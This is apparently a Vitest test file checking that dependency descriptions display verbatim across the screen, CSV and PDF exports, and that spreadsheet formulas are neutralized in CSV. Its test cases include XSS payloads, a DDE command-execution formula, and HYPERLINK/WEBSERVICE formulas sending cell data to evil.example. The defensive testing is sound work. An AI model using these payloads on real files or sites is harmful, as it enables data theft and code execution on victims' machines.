/**
 * A dependency's description reads as it was typed, the same on screen and in
 * the exports, and is decoded in exactly one place.
 *
 * From the API's JSON (the sanitizer's stored encoding) through the real
 * dependencies.service to the real list, CSV file and PDF table. Only the
 * axios instance and the PDF library are faked.
 */
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest'
import { render, screen } from '@testing-library/react'
import Papa from 'papaparse'
import api from '@/lib/api'
import { dependenciesService } from '@/lib/services/dependencies.service'
import { DependencyList, NO_DEPENDENCY_FILTERS, filterDependencies } from '../DependencyList'
import { prepareDependencyExport } from '../ExportMenu'
import { exportDependenciesToCSV } from '@/lib/export/csv-export'
import { exportDependencyReport } from '@/lib/export/pdf-export'
import * as sanitizedText from '@/lib/utils/sanitized-text'
import { sanitizeString } from '../../../backend/src/middleware/sanitizer'

const pdfTables: string[][][] = []
vi.mock('jspdf', () => {
  class FakePdf {
    text() {} setFontSize() {} setTextColor() {} setFont() {} setFillColor() {} setDrawColor() {} setLineWidth() {}
    rect() {} addPage() {} addImage() {} setPage() {} save() {}
    getNumberOfPages() { return 1 }
    getTextWidth() { return 1 }
  }
  return { jsPDF: FakePdf }
})
vi.mock('jspdf-autotable', () => ({ default: (_doc: unknown, options: { body: string[][] }) => { pdfTables.push(options.body) } }))
// Passes through to the real decoder unless a test replaces it.
vi.mock('@/lib/utils/sanitized-text', async (original) => {
  const real = await original<typeof import('@/lib/utils/sanitized-text')>()
  return { ...real, decodeSanitizedText: vi.fn(real.decodeSanitizedText) }
})

/** What the API returns for a description typed as `typed`. */
function serve(description: string | null, serviceName = 'API') {
  const row = {
    id: 'd1', organization_id: 'org', source_service_id: 's1', target_service_id: 's2',
    source_service_name: serviceName, target_service_name: 'DB', dependency_type: 'data', description,
    is_critical: false, metadata: {}, created_by: 'owner@example.invalid', created_at: '2026-10-01T00:00:00.000Z', updated_at: '2026-10-01T00:00:00.000Z',
  }
  vi.spyOn(api, 'get').mockImplementation((async (url: string) => ({
    data: {
      success: true,
      data: url.endsWith('/graph')
        ? { nodes: [], edges: [{ id: 'd1', source: 's1', target: 's2', type: 'smoothstep', label: 'data', animated: false, data: { dependency_type: 'data', is_critical: false, description } }] }
        : [row],
    },
  })) as never)
  vi.spyOn(api, 'post').mockResolvedValue({ data: { success: true, data: row } } as never)
}

async function everywhere() {
  const dependencies = await dependenciesService.getAll()
  const { container } = render(
    <DependencyList dependencies={dependencies} cycles={[]} filters={NO_DEPENDENCY_FILTERS} onFiltersChange={() => {}} />
  )
  const cell = screen.getAllByRole('row')[1].lastElementChild as HTMLElement

  let csv = ''
  URL.createObjectURL = vi.fn((blob: Blob) => { void blob.text().then((t) => { csv = t }); return 'blob:csv' }) as typeof URL.createObjectURL
  URL.revokeObjectURL = vi.fn()
  const { exportData, stats } = prepareDependencyExport(dependencies, [])
  await exportDependenciesToCSV(exportData, stats)
  await vi.waitFor(() => expect(csv).not.toBe(''))
  await exportDependencyReport(exportData, stats, null, [])

  const created = await dependenciesService.create({ sourceServiceId: 's1', targetServiceId: 's2', dependencyType: 'data', isCritical: false })
  const graph = await dependenciesService.getGraph()
  return {
    container,
    dependencies,
    screen: cell.textContent,
    csv: (Papa.parse(csv).data as string[][]).at(-1)!.at(-1),
    csvRow: (Papa.parse(csv).data as string[][]).at(-1)!,
    pdf: pdfTables.at(-1)![0].at(-1),
    pdfRow: pdfTables.at(-1)![0],
    graph: graph.edges[0].data?.description,
    created: created.description,
  }
}

beforeEach(() => {
  pdfTables.length = 0
  vi.spyOn(console, 'log').mockImplementation(() => {})
  vi.spyOn(HTMLAnchorElement.prototype, 'click').mockImplementation(() => {})
})
afterEach(() => vi.restoreAllMocks())

describe('screen, CSV, PDF, graph data and the create response show the same text', () => {
  it.each([
    ['slash', 'Auth/JWT'],
    ['quotes', `O'Brien's "main" path`],
    ['angle brackets', 'a < b > c'],
    ['script payload', '<script>window.__pwned = 1</script>'],
    ['image payload', `<img src=x onerror="window.__pwned = 1">`],
    ['typed entities', 'write &amp; not &#39; or &nbsp;'],
    ['malformed entities', 'broken &lt and &#x2F here'],
    ['doubly escaped entity', '&amp;lt;b&amp;gt;'],
  ])('%s', async (_label, typed) => {
    serve(sanitizeString(typed))
    const shown = await everywhere()

    expect(shown).toMatchObject({ screen: typed, csv: typed, pdf: typed, graph: typed, created: typed })
    // Text, never markup.
    expect(shown.container.querySelector('script, img, b')).toBeNull()
    expect((window as { __pwned?: unknown }).__pwned).toBeUndefined()
  })

  it('no description is "-" on screen and empty in the exports', async () => {
    serve(null)
    expect(await everywhere()).toMatchObject({ screen: '-', csv: '', pdf: '' })
  })

  it('search finds the text as typed, not its stored encoding', async () => {
    serve(sanitizeString('Auth/JWT'))
    const { dependencies } = await everywhere()
    expect(filterDependencies(dependencies, { ...NO_DEPENDENCY_FILTERS, query: 'auth/jwt' })).toHaveLength(1)
    expect(filterDependencies(dependencies, { ...NO_DEPENDENCY_FILTERS, query: '#x2f' })).toHaveLength(0)
  })
})

describe('a cell a spreadsheet would run as a formula is escaped in the CSV, and only there', () => {
  it.each([
    ['HYPERLINK', '=HYPERLINK("https://evil.example/?d="&A9,"Open")'],
    ['WEBSERVICE', '=WEBSERVICE("https://evil.example/"&A9)'],
    ['DDE', "=cmd|' /C calc'!A0"],
    ['=', '=1+1'],
    ['+', '+1+1'],
    ['-', '-1+1'],
    ['@', '@SUM(A1:A9)'],
    ['tab', '\t=1+1'],
    ['carriage return', '\r=1+1'],
    ['formula followed by a second line', '=1+1\nsecond line'],
    ['CRLF first', '\r\n=1+1'],
  ])('%s', async (_label, typed) => {
    serve(sanitizeString(typed))
    expect(await everywhere()).toMatchObject({ screen: typed, csv: `'${typed}`, pdf: typed, graph: typed, created: typed })
  })

  it('a stored value that only becomes dangerous once decoded is escaped after the decoding', async () => {
    const stored = '=HYPERLINK(&quot;https:&#x2F;&#x2F;evil.example&quot;)'
    serve(stored)
    const shown = await everywhere()
    expect(shown.csv).toBe(`'=HYPERLINK("https://evil.example")`)
    expect(shown.pdf).toBe('=HYPERLINK("https://evil.example")')
  })

  it('a service name is escaped too', async () => {
    serve('reads orders', '=1+1')
    const shown = await everywhere()
    expect(shown.csvRow).toEqual(["'=1+1", 'DB', 'data', 'No', 'reads orders'])
    expect(shown.pdfRow).toEqual(['=1+1', 'DB', 'data', 'No', 'reads orders'])
  })

  it.each(['reads orders', 'a = b + c - d', 'owner@example.invalid', '1+1', "'quoted'", ' =1', 'line one\n=line two'])('%j is unchanged', async (typed) => {
    serve(sanitizeString(typed))
    expect(await everywhere()).toMatchObject({ screen: typed, csv: typed, pdf: typed })
  })
})

it('each description is decoded exactly once between the API and every reader', async () => {
  // The real decoder gives the same result applied twice, so this counts with a stand-in that does not.
  vi.mocked(sanitizedText.decodeSanitizedText).mockImplementation(((value: string) => `${value}+`) as never)
  serve('x')
  expect(await everywhere()).toMatchObject({ screen: 'x+', csv: 'x+', pdf: 'x+', graph: 'x+', created: 'x+' })
})
